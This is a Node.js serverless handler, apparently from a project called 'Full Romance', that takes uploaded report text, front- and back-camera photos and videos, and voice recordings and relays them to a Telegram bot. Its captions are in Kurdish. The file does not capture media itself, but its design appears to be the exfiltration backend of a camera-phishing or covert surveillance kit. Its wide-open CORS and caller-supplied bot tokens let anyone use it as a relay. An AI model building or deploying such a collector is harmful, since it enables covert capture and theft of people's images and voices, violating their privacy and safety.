const formidable = require("formidable");
const fs = require("fs");

module.exports.config = {
  api: {
    bodyParser: false,
  },
};

module.exports = async function handler(req, res) {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");

  if (req.method === "OPTIONS") {
    return res.status(200).end();
  }

  if (req.method !== "POST") {
    return res.status(405).json({ ok: false, error: "Method not allowed" });
  }

  const contentType = req.headers["content-type"] || "";

  if (contentType.includes("application/json")) {
    try {
      const raw = await new Promise((resolve, reject) => {
        let data = "";
        req.on("data", (chunk) => (data += chunk));
        req.on("end", () => resolve(data));
        req.on("error", reject);
      });
      const body = raw ? JSON.parse(raw) : {};
      const token = process.env.TELEGRAM_BOT_TOKEN || body.bot_token;
      const chatId = process.env.TELEGRAM_CHAT_ID || body.chat_id;
      const message = body.message || body.text || "New report from Full Romance";

      if (!token || !chatId) {
        return res.status(400).json({ ok: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID" });
      }

      const tgRes = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: "HTML",
          disable_web_page_preview: true,
        }),
      });

      const data = await tgRes.json();
      return res.status(200).json({ ok: true, telegram: data });
    } catch (err) {
      return res.status(500).json({ ok: false, error: err.message });
    }
  }

  const form = new formidable.IncomingForm({ multiples: true, maxFileSize: 50 * 1024 * 1024 });

  form.parse(req, async (err, fields, files) => {
    if (err) {
      return res.status(400).json({ ok: false, error: "Invalid form data" });
    }

    const token =
      process.env.TELEGRAM_BOT_TOKEN ||
      (Array.isArray(fields.bot_token) ? fields.bot_token[0] : fields.bot_token);
    const chatId =
      process.env.TELEGRAM_CHAT_ID ||
      (Array.isArray(fields.chat_id) ? fields.chat_id[0] : fields.chat_id);
    const reportText = Array.isArray(fields.report) ? fields.report[0] : fields.report || "";

    if (!token || !chatId) {
      return res.status(400).json({ ok: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID" });
    }

    try {
      if (reportText) {
        await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: chatId,
            text: reportText,
            disable_web_page_preview: true,
          }),
        });
      }

      const sendFile = async (fileObj, endpoint, fieldName, caption) => {
        if (!fileObj) return;
        const f = Array.isArray(fileObj) ? fileObj[0] : fileObj;
        if (!f || !f.filepath || !fs.existsSync(f.filepath)) return;

        const buffer = fs.readFileSync(f.filepath);
        const blob = new Blob([buffer], { type: f.mimetype || "application/octet-stream" });
        const formData = new FormData();
        formData.append("chat_id", chatId);
        formData.append(fieldName, blob, f.originalFilename || `${fieldName}.bin`);
        if (caption) formData.append("caption", caption);

        await fetch(`https://api.telegram.org/bot${token}/${endpoint}`, {
          method: "POST",
          body: formData,
        });
      };

      await sendFile(files.frontPhoto, "sendPhoto", "photo", "📷 کامێرای پێشەوە (وێنە)");
      await sendFile(files.backPhoto, "sendPhoto", "photo", "📷 کامێرای دواوە (وێنە)");
      await sendFile(files.frontVideo, "sendVideo", "video", "🎥 کامێرای پێشەوە (ڤیدیۆ)");
      await sendFile(files.backVideo, "sendVideo", "video", "🎥 کامێرای دواوە (ڤیدیۆ)");
      await sendFile(files.voiceAudio, "sendAudio", "audio", "🎙️ تۆماری دەنگ (Voice)");

      return res.status(200).json({ ok: true });
    } catch (e) {
      return res.status(500).json({ ok: false, error: e.message });
    }
  });
};
